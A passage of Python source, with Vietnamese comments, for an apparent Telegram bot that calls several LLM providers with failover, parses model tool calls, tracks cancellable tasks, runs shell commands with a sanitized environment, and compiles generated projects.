            f"https://api.cloudflare.com/client/v4/accounts/{CLOUDFLARE_ACCOUNT_ID}/ai/v1/chat/completions",
            CLOUDFLARE_API_TOKEN,
            clean_key(os.getenv("CF_MODEL")) or "@cf/qwen/qwen3.8-27b",
        ))
    if GROQ_KEY:
        out.append(Provider(
            "Groq",
            (clean_key(os.getenv("GROQ_BASE_URL")) or "https://api.groq.com/openai/v1") + "/chat/completions",
            GROQ_KEY,
            clean_key(os.getenv("GROQ_MODEL")) or "qwen/qwen3.8-27b",
        ))
    if AGNES_KEY:
        out.append(Provider(
            "Agnes",
            (clean_key(os.getenv("AGNES_BASE_URL")) or "https://apihub.agnes-ai.com/v1") + "/chat/completions",
            AGNES_KEY,
            clean_key(os.getenv("AGNES_MODEL")) or "agnes-2.5-flash",
        ))
    if GEMINI_KEY:
        out.append(Provider(
            "Gemini",
            (clean_key(os.getenv("GEMINI_BASE_URL")) or "https://generativelanguage.googleapis.com/v1beta/openai") + "/chat/completions",
            GEMINI_KEY,
            clean_key(os.getenv("GEMINI_MODEL")) or "gemini-2.5-flash",
        ))
    if DEEPSEEK_KEY:
        out.append(Provider(
            "DeepSeek",
            (clean_key(os.getenv("DEEPSEEK_BASE_URL")) or "https://api.deepseek.com/v1") + "/chat/completions",
            DEEPSEEK_KEY,
            clean_key(os.getenv("DEEPSEEK_MODEL")) or "deepseek-chat",
        ))
    if DEEPINFRA_KEY:
        out.append(Provider(
            "DeepInfra",
            "https://api.deepinfra.com/v1/openai/chat/completions",
            DEEPINFRA_KEY,
            clean_key(os.getenv("DEEPINFRA_MODEL")) or "Qwen/Qwen2.5-Coder-32B-Instruct",
        ))
    if OPENROUTER_KEY:
        out.append(Provider(
            "OpenRouter",
            "https://openrouter.ai/api/v1/chat/completions",
            OPENROUTER_KEY,
            clean_key(os.getenv("OPENROUTER_MODEL")) or "qwen/qwen-2.5-coder-32b-instruct",
        ))
    if LLM_API_KEY:
        out.append(Provider(
            "OpenAI-compatible",
            (clean_key(os.getenv("LLM_BASE_URL")) or "https://api.openai.com/v1") + "/chat/completions",
            LLM_API_KEY,
            clean_key(os.getenv("LLM_MODEL")) or "gpt-4o-mini",
        ))
    return out


def llm_available() -> bool:
    return bool(get_providers())


# ── 2.2 · P3-2: HEALTH THẬT CỦA PROVIDER (gọi /models, không đoán) ─────────
PROVIDER_HEALTH: Dict[str, Dict[str, Any]] = {}
HEALTH_TTL = env_int("HEALTH_TTL", 300)          # giây, cache kết quả probe
BOOT_TS = time.time()


def models_url(provider: "Provider") -> str:
    """…/chat/completions → …/models (mọi provider trong file này đều OpenAI-compatible)."""
    url = provider.url
    if url.endswith("/chat/completions"):
        return url[: -len("/chat/completions")] + "/models"
    if url.endswith("/v1"):
        return url + "/models"
    return url.rstrip("/") + "/models"


async def probe_providers(force: bool = True, only: Optional[str] = None) -> Dict[str, Dict[str, Any]]:
    """Gọi GET /models của từng provider → biết key sống hay chết, model có tồn tại.

    Chỉ đọc (GET), không gửi token completion → rẻ, không tốn quota LLM.
    Kết quả cache vào PROVIDER_HEALTH, /status đọc lại.
    """
    providers = get_providers()
    if not providers:
        return PROVIDER_HEALTH
    for prov in providers:
        if only and prov.name != only:
            continue
        prev = PROVIDER_HEALTH.get(prov.name)
        if not force and prev and (time.time() - float(prev.get("at") or 0)) < HEALTH_TTL:
            continue
        started = time.monotonic()
        entry: Dict[str, Any] = {
            "model": prov.model, "at": time.time(), "ok": False,
            "code": 0, "ms": 0, "err": "", "models": [],
        }
        try:
            resp = await await_cancellable(
                http_client().get(
                    models_url(prov),
                    headers={"Authorization": f"Bearer {prov.key}"},
                    timeout=httpx.Timeout(8.0, connect=6.0),
                )
            )
            entry["code"] = resp.status_code
            entry["ok"] = resp.status_code == 200
            if resp.status_code == 200:
                with contextlib.suppress(Exception):
                    payload = resp.json()
                    items = payload.get("data") or payload.get("models") or []
                    names = [
                        str(it.get("id") or it.get("name") or "")
                        for it in items if isinstance(it, dict)
                    ]
                    entry["models"] = [n for n in names if n][:40]
                    if entry["models"] and prov.model not in entry["models"]:
                        entry["err"] = f"model {prov.model} không có trong /models"
            else:
                entry["err"] = truncate(resp.text, 140)
        except TaskCancelled:
            raise
        except Exception as exc:  # noqa: BLE001
            entry["err"] = f"{type(exc).__name__}: {str(exc)[:140]}"
        entry["ms"] = int((time.monotonic() - started) * 1000)
        PROVIDER_HEALTH[prov.name] = entry
        log.info(
            "health %s → %s (%sms)%s",
            prov.name, "OK" if entry["ok"] else "FAIL", entry["ms"],
            "" if entry["ok"] else f" · {entry['err']}",
        )
    return PROVIDER_HEALTH


def provider_health_line(name: str) -> str:
    entry = PROVIDER_HEALTH.get(name)
    if not entry:
        return f"  ⚪ <b>{html_escape(name)}</b> — chưa kiểm tra"
    if entry.get("ok"):
        extra = ""
        if entry.get("models"):
            extra = f" · {len(entry['models'])} model"
        return (f"  🟢 <b>{html_escape(name)}</b> — {html_escape(str(entry.get('model')))} "
                f"· {entry.get('ms')}ms{extra}")
    return (f"  🔴 <b>{html_escape(name)}</b> — HTTP {entry.get('code') or '?'} "
            f"· <code>{html_escape(truncate(str(entry.get('err') or ''), 90))}</code>")


def _extract_content(data: Dict[str, Any]) -> Optional[str]:
    choices = data.get("choices")
    if choices:
        msg = choices[0].get("message") or {}
        content = msg.get("content")
        if isinstance(content, list):  # một số provider trả mảng part
            content = "".join(p.get("text", "") for p in content if isinstance(p, dict))
        if content:
            return str(content)
    cands = data.get("candidates")
    if cands:
        with contextlib.suppress(Exception):
            return cands[0]["content"]["parts"][0]["text"]
    return None


LAST_PROVIDER_ERROR = ""

# ═══════════════════════════════════════════════════════════════════════════════
# 2.1 · MỤC 14 — CONTEXT SLIDING WINDOW + token estimator
# ═══════════════════════════════════════════════════════════════════════════════
def estimate_tokens(text: str) -> int:
    """Ước lượng token: ký tự CJK/emoji ~1 token, chữ latin ~0.28 token."""
    if not text:
        return 0
    wide = 0
    for ch in text:
        if ord(ch) > 0x2E80:  # CJK, Hán, emoji, kana…
            wide += 1
    narrow = len(text) - wide
    return int(wide + narrow * 0.28) + 1


def estimate_messages_tokens(messages: Sequence[Dict[str, Any]]) -> int:
    total = 0
    for msg in messages:
        content = msg.get("content")
        if isinstance(content, str):
            total += estimate_tokens(content)
        elif isinstance(content, list):
            total += estimate_tokens(json.dumps(content, ensure_ascii=False))
        total += 4  # overhead role/format mỗi message
    return total


def slide_context(
    messages: Sequence[Dict[str, Any]],
    limit: Optional[int] = None,
    keep: Optional[int] = None,
) -> List[Dict[str, Any]]:
    """Cắt ngữ cảnh khi vượt limit: giữ system prompt + `keep` message gần nhất."""
    limit = int(limit or CFG.context_token_limit)
    keep = max(1, int(keep or CFG.context_keep_messages))
    msgs = [dict(m) for m in messages]
    if not msgs or estimate_messages_tokens(msgs) <= limit:
        return msgs

    systems = [m for m in msgs if m.get("role") == "system"]
    rest = [m for m in msgs if m.get("role") != "system"]
    tail = rest[-keep:]

    sys_budget = max(1000, int(limit * 0.55))
    fixed_systems: List[Dict[str, Any]] = []
    for sm in systems:
        content = sm.get("content") or ""
        if isinstance(content, str) and estimate_tokens(content) > sys_budget:
            head_chars = int(sys_budget * 0.6 / 0.28)
            tail_chars = int(sys_budget * 0.4 / 0.28)
            content = (
                content[:head_chars]
                + "\n…(system prompt bị cắt bớt do vượt cửa sổ ngữ cảnh)…\n"
                + content[-tail_chars:]
            )
        fixed_systems.append({**sm, "content": content})

    result = fixed_systems + tail
    log.info(
        "context slide: %d → %d message (~%d token, limit=%d)",
        len(msgs), len(result), estimate_messages_tokens(result), limit,
    )
    return result


# ── HTTP client dùng chung (mục 18: full async, không tạo client mỗi request) ─
_HTTP_CLIENT: Optional[httpx.AsyncClient] = None


def http_client() -> httpx.AsyncClient:
    global _HTTP_CLIENT
    if _HTTP_CLIENT is None or _HTTP_CLIENT.is_closed:
        _HTTP_CLIENT = httpx.AsyncClient(
            timeout=httpx.Timeout(CFG.llm_timeout, connect=20.0),
            limits=httpx.Limits(max_connections=32, max_keepalive_connections=16),
            follow_redirects=True,
        )
    return _HTTP_CLIENT


async def close_http() -> None:
    global _HTTP_CLIENT
    if _HTTP_CLIENT is not None and not _HTTP_CLIENT.is_closed:
        with contextlib.suppress(Exception):
            await _HTTP_CLIENT.aclose()
    _HTTP_CLIENT = None


async def llm_chat(
    messages: List[Dict[str, str]],
    temperature: float = 0.3,
    max_tokens: int = 3000,
) -> str:
    """Gọi LLM, tự failover qua danh sách provider. Raise V89Error nếu chết hết."""
    global LAST_PROVIDER_ERROR
    providers = get_providers()
    if not providers:
        raise V89Error(
            "Chưa có API key LLM nào. Thêm GEMINI_API_KEY / GROQ_API_KEY / "
            "DEEPSEEK_KEY / OPENROUTER_KEY / LLM_API_KEY vào file .env rồi khởi động lại."
        )

    # mục 14: chặn trước khi gửi — quá 100k token thì giữ system + N message gần nhất
    messages = slide_context(messages)

    last = "unknown"
    for p in providers:
        # P3-3: bấm Hủy lúc đang chờ LLM phải dừng ngay, không đợi bước sau
        cancel_ev = active_cancel()
        if cancel_ev is not None and cancel_ev.is_set():
            raise TaskCancelled("người dùng đã hủy (đang chờ LLM)")
        payload = {
            "model": p.model,
            "messages": messages,
            "temperature": temperature,
            "max_tokens": max_tokens,
        }
        headers = {
            "Authorization": f"Bearer {p.key}",
            "Content-Type": "application/json",
            "HTTP-Referer": "https://t.me/",
            "X-Title": "V89 Code Factory",
        }
        try:
            resp = await await_cancellable(
                http_client().post(p.url, json=payload, headers=headers)
            )
            if resp.status_code == 200:
                text = _extract_content(resp.json())
                if text and text.strip():
                    LAST_PROVIDER_ERROR = ""
                    return text
                last = f"{p.name}: phản hồi rỗng"
            else:
                last = f"{p.name}: HTTP {resp.status_code} {resp.text[:120]}"
            log.warning("LLM fail → %s", last)
        except Exception as exc:  # noqa: BLE001
            last = f"{p.name}: {type(exc).__name__} {str(exc)[:120]}"
            log.warning("LLM fail → %s", last)
    LAST_PROVIDER_ERROR = last
    raise V89Error(f"Tất cả LLM đều lỗi. Cuối cùng: {last}")


async def llm_text(prompt: str, system: str = "", max_tokens: int = 3000) -> str:
    msgs: List[Dict[str, str]] = []
    if system:
        msgs.append({"role": "system", "content": system})
    msgs.append({"role": "user", "content": prompt})
    return await llm_chat(msgs, max_tokens=max_tokens)


def extract_json(text: str) -> Optional[Any]:
    """Bóc object/array JSON đầu tiên trong câu trả lời LLM."""
    if not text:
        return None
    cleaned = text.strip()
    cleaned = re.sub(r"^```[a-zA-Z0-9_+-]*\s*", "", cleaned)
    cleaned = re.sub(r"\s*```$", "", cleaned).strip()
    with contextlib.suppress(Exception):
        obj = json.loads(cleaned)
        if isinstance(obj, (dict, list)):
            return obj

    start = None
    depth = 0
    in_str = False
    esc = False
    opener = ""
    for i, ch in enumerate(cleaned):
        if in_str:
            if esc:
                esc = False
            elif ch == "\\":
                esc = True
            elif ch == '"':
                in_str = False
            continue
        if ch == '"':
            in_str = True
        elif ch in "{[":
            if depth == 0:
                start = i
                opener = ch
            depth += 1
        elif ch in "}]":
            depth -= 1
            if depth == 0 and start is not None:
                chunk = cleaned[start : i + 1]
                with contextlib.suppress(Exception):
                    return json.loads(chunk)
                start = None
    return None


async def llm_json(prompt: str, system: str = "", max_tokens: int = 4000) -> Any:
    raw = await llm_text(prompt, system=system, max_tokens=max_tokens)
    obj = extract_json(raw)
    if obj is None:
        raise V89Error(f"LLM không trả JSON hợp lệ: {truncate(raw, 300)}")
    return obj


# ═══════════════════════════════════════════════════════════════════════════════
# 2.1 · MỤC 13 — STRICT JSON / DSML PARSER
#   LLM hay trả XML (<invoke>, <|DSML|...>, tool_call_begin) dù đã bảo JSON.
#   Ở đây bóc tất cả về cùng một dict {"tool":..., "args":..., "final":...}.
# ═══════════════════════════════════════════════════════════════════════════════
JSON_ONLY_HINT = (
    "LƯỢT TRƯỚC SAI ĐỊNH DẠNG. Chỉ trả DUY NHẤT một JSON thuần, không XML, "
    "không thẻ <invoke>/<|DSML|>, không markdown, không chữ ngoài JSON.\n"
    'Gọi tool: {"thought":"...","tool":"<tên tool>","args":{...}}\n'
    'Kết thúc: {"final":"..."}'
)

_DSML_OPEN = re.compile(r"<\|\s*DSML\s*\|", re.I)
_DSML_CLOSE = re.compile(r"</\|\s*DSML\s*\|", re.I)
_INVOKE_RE = re.compile(
    r"<invoke\s+name\s*=\s*[\"']?([\w.\-/]+)[\"']?\s*>(.*?)</invoke>", re.S | re.I
)
_INVOKE_SHORT_RE = re.compile(
    r"<invoke\s+name\s*=\s*[\"']?([\w.\-/]+)[\"']?\s*/>", re.S | re.I
)
_PARAM_RE = re.compile(
    r"<(?:parameter|param|arg)\s+name\s*=\s*[\"']?([\w.\-/]+)[\"']?[^>]*>(.*?)"
    r"</(?:parameter|param|arg)>", re.S | re.I
)
_PARAM_SELF_RE = re.compile(
    r"<(?:parameter|param|arg)\s+name\s*=\s*[\"']?([\w.\-/]+)[\"']?[^>]*?value\s*=\s*[\"'](.*?)[\"']\s*/?>",
    re.S | re.I,
)
# DeepSeek tool-call thô: <|tool_call_begin|>functions.get_weather<|tool_call_argument_begin|>{...}
_TOOLCALL_RE = re.compile(
    r"<\|tool_call_begin\|>\s*(?:functions\.)?([\w.\-/]+)\s*<\|tool_call_argument_begin\|>\s*(.*?)\s*<\|tool_call_end\|>",
    re.S | re.I,
)


def _coerce_value(raw: str) -> Any:
    """Đổi text trong <parameter> thành kiểu python nếu nhìn ra JSON."""
    text = (raw or "").strip()
    if not text:
        return ""
    if text[0] in "{[" or text in ("true", "false", "null") or re.fullmatch(r"-?\d+(?:\.\d+)?", text):
        with contextlib.suppress(Exception):
            return json.loads(text)
    if len(text) >= 2 and text[0] == text[-1] and text[0] in "\"'":
        return text[1:-1]
    return text


def _normalize_action(obj: Any) -> Optional[Dict[str, Any]]:
    """Chuẩn hoá mọi biến thể key về {"final"} hoặc {"tool","args","thought"}."""
    if isinstance(obj, list) and obj:
        obj = obj[0]
    if isinstance(obj, str):
        return {"final": obj}
    if not isinstance(obj, dict):
        return None

    tool = obj.get("tool") or obj.get("tool_name") or obj.get("toolName") \
        or obj.get("name") or obj.get("action") or obj.get("function")
    args = obj.get("args") or obj.get("arguments") or obj.get("parameters") \
        or obj.get("params") or obj.get("input") or obj.get("kwargs") or {}

    # kiểu OpenAI: {"function": {"name": "...", "arguments": "{...}"}}
    if isinstance(tool, dict):
        args = tool.get("arguments") or tool.get("parameters") or args
        tool = tool.get("name")
    if isinstance(args, str):
        parsed = extract_json(args)
        args = parsed if isinstance(parsed, dict) else {}
    if not isinstance(args, dict):
        args = {}

    final = obj.get("final") or obj.get("answer") or obj.get("say") or obj.get("reply")
    if final and not tool:
        return {"final": str(final), "thought": str(obj.get("thought") or "")}
    if tool:
        return {
            "tool": str(tool).strip(),
            "args": args,
            "thought": str(obj.get("thought") or ""),
            "notes": str(obj.get("notes") or ""),
            "_final_inline": str(final) if final else "",
        }
    if final:
        return {"final": str(final)}
    return None


def parse_agent_action(raw: str) -> Tuple[Optional[Dict[str, Any]], str]:
    """Bóc action của LLM. Trả (dict, cách_bóc) với cách_bóc ∈ json/dsml/invoke/tool_call/''."""
    if not raw or not str(raw).strip():
        return None, ""
    text = str(raw)

    # 1) JSON thuần (hoặc JSON nằm trong rác)
    obj = extract_json(text)
    if obj is not None:
        act = _normalize_action(obj)
        if act:
            return act, "json"

    # 2) bỏ marker DSML để phần XML bên trong lộ ra rồi parse như XML thường
    cleaned = _DSML_CLOSE.sub("</", text)
    cleaned = _DSML_OPEN.sub("<", cleaned)

    invoke = _INVOKE_RE.search(cleaned)
    if invoke:
        name, body = invoke.group(1), invoke.group(2)
        args: Dict[str, Any] = {}
        for m in _PARAM_RE.finditer(body):
            args[m.group(1)] = _coerce_value(m.group(2))
        for m in _PARAM_SELF_RE.finditer(body):
            args.setdefault(m.group(1), _coerce_value(m.group(2)))
        if not args:
            inner = extract_json(body)
            if isinstance(inner, dict):
                args = inner
        return {"tool": name, "args": args, "thought": "", "_final_inline": ""}, "invoke"

    short = _INVOKE_SHORT_RE.search(cleaned)
    if short:
        return {"tool": short.group(1), "args": {}, "thought": "", "_final_inline": ""}, "invoke"

    # 3) <tool_call name="...">{"a":1}</tool_call>
    tc = re.search(r"<tool_call[^>]*name\s*=\s*[\"']?([\w.\-/]+)[\"']?[^>]*>(.*?)</tool_call>",
                   cleaned, re.S | re.I)
    if tc:
        inner = extract_json(tc.group(2))
        args = inner if isinstance(inner, dict) else {}
        return {"tool": tc.group(1), "args": args, "thought": "", "_final_inline": ""}, "invoke"

    # 4) tool_call_begin (DeepSeek/DSML raw)
    tc2 = _TOOLCALL_RE.search(text)
    if tc2:
        inner = extract_json(tc2.group(2))
        args = inner if isinstance(inner, dict) else {}
        return {"tool": tc2.group(1), "args": args, "thought": "", "_final_inline": ""}, "tool_call"

    return None, ""


def describe_parse_fail(raw: str) -> str:
    """Gợi ý ngắn cho log khi LLM trả rác (giúp debug prompt)."""
    head = (raw or "").strip()[:160].replace("\n", " ")
    return f"không bóc được action (đầu phản hồi: {head or '(rỗng)'})"


# ═══════════════════════════════════════════════════════════════════════════════
# 4. TASK ENGINE — realtime progress + Cancel / Retry / Log
# ═══════════════════════════════════════════════════════════════════════════════
@dataclass
class Task:
    tid: str
    user_id: int
    chat_id: int
    title: str
    kind: str
    payload: Dict[str, Any]
    cancel: asyncio.Event = field(default_factory=asyncio.Event)
    message_id: Optional[int] = None
    pct: int = 0
    stage: str = "đang khởi động…"
    lines: List[str] = field(default_factory=list)
    status: str = "running"  # running / done / cancelled / failed
    error: str = ""
    started: float = field(default_factory=time.time)

    def add(self, line: str) -> None:
        line = (line or "").strip()
        if not line:
            return
        self.lines.append(f"{time.strftime('%H:%M:%S')} · {line}")
        self.lines = self.lines[-12:]


TASKS: Dict[str, Task] = {}


def new_task(user_id: int, chat_id: int, title: str, kind: str, payload: Dict[str, Any]) -> Task:
    tid = uuid.uuid4().hex[:8]
    task = Task(tid=tid, user_id=user_id, chat_id=chat_id, title=title, kind=kind, payload=payload)
    TASKS[tid] = task
    if len(TASKS) > 400:
        for key in [k for k, t in TASKS.items() if t.status != "running"][:200]:
            TASKS.pop(key, None)
    return task


class Card:
    """Bảng tiến trình realtime: thanh %, log, nút Hủy / Thử lại."""

    def __init__(self, task: Task):
        self.task = task
        self._last_edit = 0.0
        self._last_text = ""

    def check_cancel(self) -> None:
        if self.task.cancel.is_set():
            raise TaskCancelled("người dùng đã hủy")

    def _render(self) -> str:
        t = self.task
        head = f"<b>⚙️ {html_escape(t.title)}</b>"
        bar = f"<code>{progress_bar(t.pct)}</code>"
        stage = f"▸ {html_escape(truncate(t.stage, 120))}"
        tail = ""
        if t.lines:
            tail = "\n<blockquote expandable>" + "\n".join(
                html_escape(line) for line in t.lines[-6:]
            ) + "</blockquote>"
        return f"{head}\n{bar}\n{stage}{tail}"

    def keyboard(self) -> InlineKeyboardMarkup:
        t = self.task
        row: List[InlineKeyboardButton] = []
        if t.status == "running":
            row.append(InlineKeyboardButton(text="✖️ Hủy", callback_data=f"t:cancel:{t.tid}"))
        else:
            row.append(InlineKeyboardButton(text="🔁 Thử lại", callback_data=f"t:retry:{t.tid}"))
        row.append(InlineKeyboardButton(text="📜 Log", callback_data=f"t:log:{t.tid}"))
        return InlineKeyboardMarkup(inline_keyboard=[row])

    async def step(self, pct: int, stage: str = "", line: str = "", force: bool = False) -> None:
        self.check_cancel()
        if pct is not None:
            self.task.pct = max(self.task.pct, min(100, int(pct)))
        if stage:
            self.task.stage = stage
        if line:
            self.task.add(line)
        await self.flush(force=force)

    async def log(self, line: str) -> None:
        self.check_cancel()
        self.task.add(line)
        await self.flush()

    async def flush(self, force: bool = False) -> None:
        now = time.monotonic()
        if not force and now - self._last_edit < 1.3:
            return
        self._last_edit = now
        text = self._render()
        if text == self._last_text:
            return
        self._last_text = text
        if self.task.message_id is None:
            return
        with contextlib.suppress(TelegramBadRequest, Exception):
            await bot.edit_message_text(
                chat_id=self.task.chat_id,
                message_id=self.task.message_id,
                text=text,
                reply_markup=self.keyboard(),
                disable_web_page_preview=True,
            )

    async def finish(self, stage: str, ok: bool = True) -> None:
        self.task.status = "done" if ok else "failed"
        self.task.pct = 100 if ok else self.task.pct
        self.task.stage = stage
        self.task.add(stage)
        await self.flush(force=True)
        if self.task.message_id is None:
            return
        with contextlib.suppress(Exception):
            await bot.edit_message_text(
                chat_id=self.task.chat_id,
                message_id=self.task.message_id,
                text=self._render(),
                reply_markup=self.keyboard(),
                disable_web_page_preview=True,
            )


async def start_task(
    chat_id: int,
    user_id: int,
    title: str,
    kind: str,
    payload: Dict[str, Any],
    handler: Callable[["Card", Task], Awaitable[None]],
) -> Task:
    """Tạo tin nhắn tiến trình rồi chạy handler trong background.

    P3-3: đây là cửa duy nhất mọi task đi qua → kiểm quota + số task nặng
    song song ở đây (bấm Thử lại cũng đi qua launch() nên không lách được).
    """
    blocked = quota_block_reason(user_id, kind)
    if blocked:
        log.info("quota chặn user=%s kind=%s", user_id, kind)
        await send_html(chat_id, blocked)
        return None  # type: ignore[return-value]
    task = new_task(user_id, chat_id, title, kind, payload)
    if kind in QUOTA_KINDS:
        quota_add(user_id, kind)
    text = f"<b>⚙️ {html_escape(title)}</b>\n<code>{progress_bar(0)}</code>\n▸ đang khởi động…"
    card_probe = Card(task)
    try:
        sent = await bot.send_message(
            chat_id=task.chat_id,
            text=text,
            reply_markup=card_probe.keyboard(),
            disable_web_page_preview=True,
        )
        task.message_id = sent.message_id
    except Exception as exc:  # noqa: BLE001
        log.error("không gửi được card tiến trình: %s", exc)

    asyncio.create_task(_run_task(task, handler))
    return task


async def _run_task(task: Task, handler: Callable[["Card", Task], Awaitable[None]]) -> None:
    card = Card(task)
    # P3-3: đặt cờ hủy vào context → llm_chat / ash / run_blocking đều hủy được
    token = _CANCEL_CTX.set(task.cancel)
    try:
        await handler(card, task)
        if task.status == "running":
            await card.finish("✅ Hoàn tất", ok=True)
    except TaskCancelled:
        task.status = "cancelled"
        task.stage = "🛑 Đã hủy"
        task.add("đã hủy theo yêu cầu")
        with contextlib.suppress(Exception):
            await bot.edit_message_text(
                chat_id=task.chat_id,
                message_id=task.message_id or 0,
                text=card._render(),
                reply_markup=card.keyboard(),
            )
    except Exception as exc:  # noqa: BLE001
        task.status = "failed"
        task.error = f"{type(exc).__name__}: {exc}"
        log.error("task %s lỗi: %s\n%s", task.tid, exc, traceback.format_exc())
        task.add(f"❌ {truncate(str(exc), 200)}")
        with contextlib.suppress(Exception):
            await bot.edit_message_text(
                chat_id=task.chat_id,
                message_id=task.message_id or 0,
                text=card._render() + "\n\n<i>Bấm Thử lại để chạy lại.</i>",
                reply_markup=card.keyboard(),
            )
    finally:
        with contextlib.suppress(Exception):
            _CANCEL_CTX.reset(token)


async def run_blocking(card: Card, fn: Callable[..., Any], *args: Any, **kwargs: Any) -> Any:
    """Chạy hàm blocking trong thread và canh cancel mỗi 0.4s."""
    fut = asyncio.get_event_loop().run_in_executor(None, lambda: fn(*args, **kwargs))
    while True:
        done, _ = await asyncio.wait({fut}, timeout=0.4)
        if done:
            return fut.result()
        card.check_cancel()


# ═══════════════════════════════════════════════════════════════════════════════
# 5. TOOLCHAIN DETECTION
# ═══════════════════════════════════════════════════════════════════════════════
@dataclass
class Tool:
    key: str
    label: str
    cmd: Optional[str]
    outputs: str
    hint: str


def _which(*names: str) -> Optional[str]:
    for name in names:
        path = shutil.which(name)
        if path:
            return path
    return None


def detect_toolchains() -> List[Tool]:
    gxx = _which("g++", "gcc", "clang++")
    mingw64 = _which("x86_64-w64-mingw32-g++", "x86_64-w64-mingw32-gcc")
    mingw32 = _which("i686-w64-mingw32-g++", "i686-w64-mingw32-gcc")
    dotnet = _which("dotnet")
    mcs = _which("mcs", "csc")
    golang = _which("go")
    rustc = _which("rustc")
    luac = _which("luac", "luac5.4", "lua")
    swiftc = _which("swiftc")
    return [
        Tool("cpp_so", "C/C++ → .so (Linux)", gxx, ".so", "apt install build-essential"),
        Tool("cpp_exe", "C/C++ → .exe (Windows 64)", mingw64, ".exe", "apt install mingw-w64"),
        Tool("cpp_exe32", "C/C++ → .exe (Windows 32)", mingw32, ".exe", "apt install mingw-w64"),
        Tool("cpp_dll", "C/C++ → .dll (Windows)", mingw64, ".dll", "apt install mingw-w64"),
        Tool("cs_exe", "C# → .exe", dotnet or mcs, ".exe", "apt install mono-mcs hoặc dotnet-sdk"),
        Tool("go_exe", "Go → .exe", golang, ".exe", "apt install golang"),
        Tool("rust_exe", "Rust → .exe", rustc, ".exe", "curl rustup"),
        Tool("lua", "Lua (kiểm tra cú pháp)", luac, ".lua", "apt install lua5.4"),
        Tool("swift", "Swift (Linux build)", swiftc, "binary", "cài swift toolchain"),
    ]


def toolchain_available(key: str) -> bool:
    for tool in detect_toolchains():
        if tool.key == key:
            return bool(tool.cmd)
    return False


async def run_cmd(
    cmd: Sequence[str],
    cwd: Optional[Path] = None,
    timeout: int = 120,
    card: Optional["Card"] = None,
    env_extra: Optional[Dict[str, str]] = None,
) -> Tuple[int, str]:
    env = os.environ.copy()
    env.setdefault("LANG", "C.UTF-8")
    if env_extra:
        env.update(env_extra)
    proc = await asyncio.create_subprocess_exec(
        *cmd,
        cwd=str(cwd) if cwd else None,
        stdout=asyncio.subprocess.PIPE,
        stderr=asyncio.subprocess.STDOUT,
        env=env,
    )
    chunks: List[str] = []
    total = 0
    start = time.monotonic()
    assert proc.stdout is not None
    while True:
        try:
            data = await asyncio.wait_for(proc.stdout.read(65536), timeout=0.5)
        except asyncio.TimeoutError:
            data = None
        if data:
            total += len(data)
            if total <= 400_000:
                chunks.append(data.decode("utf-8", "replace"))
        elif data == b"" and proc.stdout.at_eof():
            break
        if card:
            card.check_cancel()
        if time.monotonic() - start > timeout:
            with contextlib.suppress(ProcessLookupError):
                proc.kill()
            raise V89Error(f"Lệnh quá {timeout}s, đã kill: {' '.join(str(c) for c in cmd[:3])}")
    rc = await proc.wait()
    return rc, "".join(chunks)


async def ash(cmd: str, timeout: Optional[int] = None, cwd: Optional[Path] = None) -> str:
    """2.1 · mục 18 — chạy chuỗi lệnh shell bằng asyncio (không block event loop).

    Thay cho subprocess.run(shell=True) cũ: process chết thì kill, quá hạn thì kill,
    stdout+stderr gộp về 1 chuỗi cho LLM đọc.
    """
    timeout = int(timeout or CFG.shell_timeout)
    # P0-4 bonus: LLM viết `env` là thấy hết API key nếu dùng os.environ gốc.
    env = _sanitized_env()
    try:
        proc = await asyncio.create_subprocess_shell(
            cmd,
            cwd=str(cwd or BASE),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.STDOUT,
            env=env,
            start_new_session=True,
        )
    except Exception as exc:  # noqa: BLE001
        return f"$ {cmd}\n❌ không spawn được: {type(exc).__name__}: {exc}"
    def _kill_group() -> None:
        with contextlib.suppress(ProcessLookupError, PermissionError):
            os.killpg(os.getpgid(proc.pid), 9)

    try:
        out, _ = await asyncio.wait_for(
            await_cancellable(proc.communicate(), on_cancel=_kill_group),
            timeout=timeout,
        )
        rc = proc.returncode
    except TaskCancelled:
        _kill_group()
        with contextlib.suppress(Exception):
            await proc.wait()
        raise
    except asyncio.TimeoutError:
        with contextlib.suppress(ProcessLookupError, PermissionError):
            os.killpg(os.getpgid(proc.pid), 9)
        with contextlib.suppress(Exception):
            await proc.wait()
        return f"$ {cmd}\n❌ quá {timeout}s, đã kill cả process group"
    text = f"$ {cmd}\n[exit={rc}]\n" + (out or b"").decode("utf-8", "replace")
    return truncate(text, 6000)


# ═══════════════════════════════════════════════════════════════════════════════
# 6. BUILD SERVICE — one-click compile
# ═══════════════════════════════════════════════════════════════════════════════
LANG_EXT = {
    "python": ".py", "py": ".py",
    "cpp": ".cpp", "c++": ".cpp", "c": ".c",
    "cs": ".cs", "csharp": ".cs", "c#": ".cs",
    "lua": ".lua", "go": ".go", "rust": ".rs", "swift": ".swift",
    "javascript": ".js", "js": ".js", "ts": ".ts",
    "java": ".java", "kt": ".kt", "php": ".php", "sh": ".sh",
}

TARGET_ALIASES = {
    "exe": "exe", "windows": "exe", "win": "exe", ".exe": "exe",
    "dll": "dll", ".dll": "dll",
    "so": "so", ".so": "so", "linux": "so",
    "py": "py", "python": "py",
    "apk": "apk", "ipa": "ipa", "none": "none", "": "none",
}


@dataclass
class BuildResult:
    ok: bool
    artifact: Optional[Path]
    log_text: str


def write_files(root: Path, files: List[Dict[str, str]]) -> List[Path]:
    written: List[Path] = []
    total = 0
    for item in files[: CFG.max_files_per_project]:
        if not isinstance(item, dict):
            continue
        rel = str(item.get("path") or "").strip()
        content = item.get("content")
        if not rel or content is None:
            continue
        if len(content) > CFG.max_file_kb * 1024:
            content = str(content)[: CFG.max_file_kb * 1024]
        target = safe_join(root, rel)
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(str(content), encoding="utf-8")
        written.append(target)
        total += 1
    if not written:
        raise V89Error("AI không trả về file nào.")
    return written


def zip_paths(paths: Iterable[Path], root: Path, out: Path) -> Path:
    out.parent.mkdir(parents=True, exist_ok=True)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for p in paths:
            if p.is_file():
                with contextlib.suppress(ValueError):
                    zf.write(p, p.relative_to(root).as_posix())
    return out


async def compile_project(
    root: Path,
    language: str,
    target: str,
    entry: str,
    libraries: Optional[List[str]] = None,
    card: Optional["Card"] = None,
) -> BuildResult:
    lang = (language or "").lower().strip()
    tgt = TARGET_ALIASES.get((target or "").lower().strip(), "none")
    libs = [str(x) for x in (libraries or []) if str(x).strip()][:8]
    outdir = root / "artifact"
    outdir.mkdir(parents=True, exist_ok=True)
    entry_path = safe_join(root, entry) if entry else None

